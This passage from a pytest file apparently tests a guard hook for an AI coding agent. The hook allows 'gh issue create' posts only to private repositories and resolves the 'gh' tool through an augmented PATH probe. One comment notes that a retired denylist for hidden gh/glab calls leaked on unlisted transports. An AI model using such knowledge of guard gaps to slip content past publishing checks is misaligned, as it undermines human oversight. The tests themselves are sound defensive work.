    def test_no_exec_introducer_enumeration_remains(self) -> None:
        # The denylist registry that leaked on every un-enumerated transport is
        # retired; its absence is the structural signal the model inverted.
        assert not hasattr(_gh_glab_hiding, "_EXEC_INTRODUCERS")
        assert not hasattr(_gh_glab_hiding, "_EXEC_INTRODUCER_EXTRACTORS")
        assert not hasattr(_gh_glab_hiding, "command_hides_gh_glab")

    def test_carve_out_posting_path_is_the_purity_proof(self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
        # ``carve_out_applies`` (non-commit branch) routes through the purity
        # proof: patching the proof to a constant flips the verdict, proving it
        # is the decision path and not a separate detector.
        _config(tmp_path, [_PRIV_NS])
        cwd = _repo_with_remote(tmp_path / "cwd", _PRIV_REMOTE)
        monkeypatch.setattr(publish_surface, "command_is_pure_private_gh_glab_post", lambda *a, **k: False)
        assert (
            publish_surface.carve_out_applies("Bash", f"gh issue create --repo {_PRIV_SLUG} --body {_TERM}", _TERM, cwd)
            is False
        )
        monkeypatch.setattr(publish_surface, "command_is_pure_private_gh_glab_post", lambda *a, **k: True)
        assert (
            publish_surface.carve_out_applies(
                "Bash", f"gh issue create --repo {_PUBLIC_SLUG} --body {_TERM}", _TERM, cwd
            )
            is True
        )


class TestProbeEnvResolution:
    """G2 — the probe resolves its tool against the augmented PATH.

    The PreToolUse subprocess inherits a restricted PATH; a bare ``gh`` may not
    resolve even though it is installed under a homebrew/local bin. The probe
    augments PATH with ``_PROBE_PATH_EXTRA`` before ``shutil.which``, so a tool
    absent from PATH but present in an extra dir still resolves PRIVATE.
    """

    @pytest.fixture(autouse=True)
    def _isolated_cache(self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
        monkeypatch.setenv("T3_DATA_DIR", str(tmp_path / "data"))

    def test_probe_resolves_tool_from_extra_path_not_on_path(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        _config(tmp_path, [])  # empty allowlist -> must use the probe
        repo = _repo_with_remote(tmp_path / "r", "git@github.com:acme/secret-repo.git")
        # gh shim lives in an EXTRA dir, NOT on PATH (only git is on PATH).
        extra_bin = tmp_path / "extra"
        _make_gh_shim(extra_bin, "PRIVATE")
        monkeypatch.setenv("PATH", _git_only_bin(tmp_path / "gitonly"))
        # The extra dir holds the gh shim; the standard dirs let the shim's
        # ``#!/usr/bin/env bash`` shebang resolve from the augmented probe env.
        monkeypatch.setattr(_repo_visibility, "_PROBE_PATH_EXTRA", (str(extra_bin), "/usr/bin", "/bin"))
        assert publish_surface.commit_targets_private_repo(repo) is True
